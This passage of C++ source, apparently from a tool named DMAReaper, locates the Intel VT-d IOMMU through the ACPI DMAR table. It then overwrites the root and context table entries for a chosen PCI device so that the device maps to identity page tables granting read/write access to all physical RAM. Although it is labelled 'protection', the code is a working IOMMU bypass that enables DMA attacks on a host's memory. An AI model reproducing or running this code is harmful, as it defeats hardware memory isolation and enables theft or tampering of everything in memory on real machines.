    if (!ReadBytes(m_iommuTableAddr, sizeof(dmarHeader), (uint8_t*)&dmarHeader)) {
        LogVerbose("[-] Failed to read DMAR header\n");
        return 0;
    }

    LogVerbose("[+] DMAR table at: 0x%016llX (Length: %u)\n", m_iommuTableAddr, dmarHeader.Header.Length);

    if (dmarHeader.Header.Length <= sizeof(DMAR_HEADER)) {
        LogVerbose("[-] Invalid DMAR table length\n");
        return 0;
    }

    LogVerbose("[+] Host Address Width: %d bits\n", dmarHeader.HostAddressWidth + 1);

    std::vector<uint8_t> tableData(dmarHeader.Header.Length);
    if (!ReadBytes(m_iommuTableAddr, dmarHeader.Header.Length, tableData.data())) {
        LogVerbose("[-] Failed to read full DMAR table\n");
        return 0;
    }

    size_t offset = sizeof(DMAR_HEADER);
    while (offset + 4 <= dmarHeader.Header.Length) {
        uint16_t structType = *(uint16_t*)(tableData.data() + offset);
        uint16_t structLength = *(uint16_t*)(tableData.data() + offset + 2);

        if (structLength == 0) break;

        // DRHD = 0x0000
        if (structType == 0x0000 && offset + sizeof(DMAR_DRHD) <= dmarHeader.Header.Length) {
            DMAR_DRHD* drhd = (DMAR_DRHD*)(tableData.data() + offset);
            LogUI("[+] IOMMU found\n");
            LogVerbose("[+] Found DRHD: Segment=%d, Flags=0x%02X\n", drhd->Segment, drhd->Flags);
            LogVerbose("[+] Intel VT-d MMIO Base: 0x%016llX\n", drhd->RegisterBase);
            return drhd->RegisterBase;
        }

        offset += structLength;
    }

    LogUI("[-] IOMMU not configured\n");
    LogVerbose("[-] No DRHD structure found in DMAR table\n");
    return 0;
}

uint64_t DMAReaper::BuildIntelIdentityPageTables(uint64_t baseAddr) {
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;

    LogVerbose("[*] Building Intel identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB

    // Intel VT-d PTE: R=bit0, W=bit1, SuperPage=bit7
    const uint64_t PERM_BITS = 0x3;  // R + W
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // Build PML4
    LogVerbose("[*] Writing PML4 table...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    // Build PDPT
    LogVerbose("[*] Writing PDPT table (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < numGbToMap; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }

    // Build PD tables with 2MB large pages
    LogVerbose("[*] Writing %d PD tables...\n", numGbToMap);
    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    LogVerbose("[+] Intel page tables built: %d GB identity mapping\n", numGbToMap);
    return pml4Addr;
}

bool DMAReaper::ReadRootTableEntry(uint64_t rootTableBase, uint8_t bus, INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return ReadBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (uint8_t*)&rte);
}

bool DMAReaper::WriteRootTableEntry(uint64_t rootTableBase, uint8_t bus, const INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return WriteBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (const uint8_t*)&rte);
}

bool DMAReaper::ReadContextTableEntry(uint64_t contextTableBase, uint8_t devfn, INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return ReadBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (uint8_t*)&cte);
}

bool DMAReaper::WriteContextTableEntry(uint64_t contextTableBase, uint8_t devfn, const INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return WriteBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (const uint8_t*)&cte);
}

bool DMAReaper::IntelPreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    LogUI("[*] Applying protection...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection\n");
    LogVerbose("============================================================\n");
    LogVerbose("  MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    LogVerbose("[*] Target: Bus %02X, Dev %02X, Func %X (devfn=0x%02X)\n\n", bus, dev, func, devfn);

    // Step 1: Get Root Table Base
    LogVerbose("[*] Step 1: Locating Root Table Base...\n");
    uint64_t rootTableBase = GetDeviceTableBase(mmioBase);
    if (rootTableBase == 0) {
        LogUI("[-] Failed to locate root table\n");
        LogVerbose("[-] Failed to get Root Table Base\n");
        return false;
    }
    LogVerbose("[+] Root Table Base: 0x%016llX\n\n", rootTableBase);

    // Step 2: Read current Root Table Entry
    LogVerbose("[*] Step 2: Reading Root Table Entry for bus %02X...\n", bus);
    INTEL_ROOT_TABLE_ENTRY currentRte;
    if (!ReadRootTableEntry(rootTableBase, bus, currentRte)) {
        LogVerbose("[-] Failed to read Root Table Entry\n");
        return false;
    }

    bool rtePresent = currentRte.IsPresent();
    uint64_t contextTableBase = currentRte.GetContextTablePtr();

    LogVerbose("[+] Current RTE: Present=%s, ContextTable=0x%016llX\n\n",
          rtePresent ? "YES" : "NO", contextTableBase);

    // Step 3: Find memory for our structures
    LogVerbose("[*] Step 3: Finding memory for page tables and context table...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find unused memory\n");
        return false;
    }

    uint64_t pageTableBase = tableMemory;
    uint64_t newContextTableBase = tableMemory + 0x50000;

    // Step 4: Build identity-mapped page tables
    LogUI("[*] Building page tables...\n");
    LogVerbose("[*] Step 4: Building page tables...\n");
    uint64_t pageTableRoot = BuildIntelIdentityPageTables(pageTableBase);
    if (pageTableRoot == 0) {
        LogUI("[-] Failed to build page tables\n");
        LogVerbose("[-] Failed to build page tables\n");
        return false;
    }
    LogVerbose("[+] Page tables at: 0x%016llX\n\n", pageTableRoot);

    // Step 5: Create Context Table
    LogUI("[*] Configuring device...\n");
    LogVerbose("[*] Step 5: Creating Context Table...\n");

    uint8_t contextTable[0x1000] = {0};
    INTEL_CONTEXT_TABLE_ENTRY* ctePtr = (INTEL_CONTEXT_TABLE_ENTRY*)contextTable + devfn;

    ctePtr->lo = 0x1 |                                    // Present
                 (1ULL << 2) |                            // Translation Type = 1
                 (pageTableRoot & 0x000FFFFFFFFFF000ULL); // Page Table Pointer
    ctePtr->hi = 0x2 |                                    // AGAW = 2 (48-bit)
                 (1ULL << 8);                             // Domain ID = 1

    if (!WriteBytes(newContextTableBase, 0x1000, contextTable)) {
        LogVerbose("[-] Failed to write Context Table\n");
        return false;
    }
    LogVerbose("[+] Context Table at: 0x%016llX\n\n", newContextTableBase);

    // Step 6: Update Root Table Entry
    LogVerbose("[*] Step 6: Updating Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY newRte;
    newRte.lo = 0x1 | (newContextTableBase & 0x000FFFFFFFFFF000ULL);
    newRte.hi = 0;

    if (!WriteRootTableEntry(rootTableBase, bus, newRte)) {
        LogUI("[-] Failed to configure device\n");
        LogVerbose("[-] Failed to write Root Table Entry\n");
        return false;
    }

    // Reinforce write
    for (int i = 0; i < 10; i++) {
        WriteRootTableEntry(rootTableBase, bus, newRte);
        Sleep(5);
    }
    LogVerbose("[+] Root Table Entry written successfully\n\n");

    // Step 7: Verify
    LogVerbose("[*] Step 7: Verifying...\n");
    INTEL_ROOT_TABLE_ENTRY verifyRte;
    bool verified = false;
    if (ReadRootTableEntry(rootTableBase, bus, verifyRte)) {
        if (verifyRte.IsPresent() && verifyRte.GetContextTablePtr() == newContextTableBase) {
            LogVerbose("[+] Root Table Entry verification PASSED!\n");
            verified = true;
        } else {
            LogVerbose("[!] WARNING: Root Table Entry values unexpected\n");
        }
    }

    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection Complete\n");
    LogVerbose("============================================================\n");
    LogVerbose("  Verified: %s\n", verified ? "YES" : "NO");
    LogVerbose("============================================================\n\n");

    return verified;
}

bool DMAReaper::AnalyzeIntelPageTableRanges(uint64_t pageTableRoot, int level) {
    if (pageTableRoot == 0) {
        LogVerbose("  No page table - pass-through mode\n");
        return true;
    }

    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        LogVerbose("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    if (!(pml4Entries[0] & 0x1)) {
        LogVerbose("  BLOCKED: All memory (PML4[0] not present)\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        LogVerbose("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t ramGigabytes = m_config.ramSizeGB;
    if (ramGigabytes == 0 || ramGigabytes > 512) ramGigabytes = 64;

    uint64_t allowedGB = 0, blockedGB = 0;
    uint64_t* pdptEntries = (uint64_t*)pdptData;
    for (uint64_t gb = 0; gb < ramGigabytes; gb++) {
        if (pdptEntries[gb] & 0x1) {
            allowedGB++;
        } else {
            blockedGB++;
        }
    }

    LogVerbose("  ALLOWED: %llu GB, BLOCKED: %llu GB\n", allowedGB, blockedGB);
    return true;
}

bool DMAReaper::IntelScanRootTable(uint64_t rootTableBase) {
    LogVerbose("Scanning for PROTECTED devices (Intel VT-d, Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint8_t bus, dev, func;
        int translationType;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    for (uint8_t bus = 0; bus <= 10; bus++) {
        INTEL_ROOT_TABLE_ENTRY rte;
        if (!ReadRootTableEntry(rootTableBase, bus, rte)) {
            continue;
        }

        if (!rte.IsPresent()) continue;

        uint64_t contextTableBase = rte.GetContextTablePtr();
        if (contextTableBase == 0) continue;

        for (uint8_t devfn = 0; devfn < 256; devfn++) {
            INTEL_CONTEXT_TABLE_ENTRY cte;
            if (!ReadContextTableEntry(contextTableBase, devfn, cte)) {
                continue;
            }

            if (!cte.IsPresent()) continue;

            int translationType = cte.GetTranslationType();
            uint64_t pageTableRoot = cte.GetPageTablePtr();

            if (translationType == 1 && pageTableRoot != 0) {
                ProtectedDevice pd;
                pd.bus = bus;
                pd.dev = (devfn >> 3) & 0x1F;
                pd.func = devfn & 0x07;
                pd.translationType = translationType;
                pd.pageTableRoot = pageTableRoot;

                protectedList.push_back(pd);
                protectedDevices++;
            }
        }
    }

    if (protectedDevices == 0) {
        LogVerbose("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    LogVerbose("============================================================\n");
    LogVerbose("  Found %d PROTECTED devices:\n", protectedDevices);
    LogVerbose("============================================================\n\n");

    for (const auto& pd : protectedList) {
        LogVerbose("%02X:%02X.%X     Type=%d     0x%016llX\n",
              pd.bus, pd.dev, pd.func, pd.translationType, pd.pageTableRoot);
    }

    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        LogVerbose("\n  Page Table 0x%016llX\n", pd.pageTableRoot);
        AnalyzeIntelPageTableRanges(pd.pageTableRoot, 4);
    }

    return true;
}

bool DMAReaper::IntelDiagnosticScan(uint64_t mmioBase, uint16_t targetDeviceId) {
    LogVerbose("============================================================\n");
    LogVerbose("  Intel DIAGNOSTIC MODE - Read Only Scan\n");
    LogVerbose("============================================================\n\n");

    try {
        uint64_t rootTableBase = GetDeviceTableBase(mmioBase);
        LogVerbose("    Root Table Base: 0x%016llX\n", rootTableBase);

        uint8_t bus = (targetDeviceId >> 8) & 0xFF;
        uint8_t dev = (targetDeviceId >> 3) & 0x1F;
        uint8_t func = targetDeviceId & 0x07;
        uint8_t devfn = (dev << 3) | func;

        LogVerbose("    Target: Bus %02X, Dev %02X, Func %X\n", bus, dev, func);

        INTEL_ROOT_TABLE_ENTRY rte;
        if (ReadRootTableEntry(rootTableBase, bus, rte)) {
            LogVerbose("    RTE Present: %s, ContextTable: 0x%016llX\n",
                      rte.IsPresent() ? "YES" : "NO", rte.GetContextTablePtr());

            if (rte.IsPresent()) {
                uint64_t ctxBase = rte.GetContextTablePtr();
                INTEL_CONTEXT_TABLE_ENTRY cte;
                if (ReadContextTableEntry(ctxBase, devfn, cte)) {
                    LogVerbose("    CTE Present: %s, Type: %d, PageTable: 0x%016llX\n",
                              cte.IsPresent() ? "YES" : "NO",
                              cte.GetTranslationType(),
                              cte.GetPageTablePtr());

                    if (cte.IsPresent() && cte.GetTranslationType() == 1) {
                        AnalyzeIntelPageTableRanges(cte.GetPageTablePtr(), 4);
                    }
                }
            }
        }

        return true;
    } catch (const std::exception& e) {
        LogVerbose("[-] Error during diagnostic scan: %s\n", e.what());
        return false;
    }
}
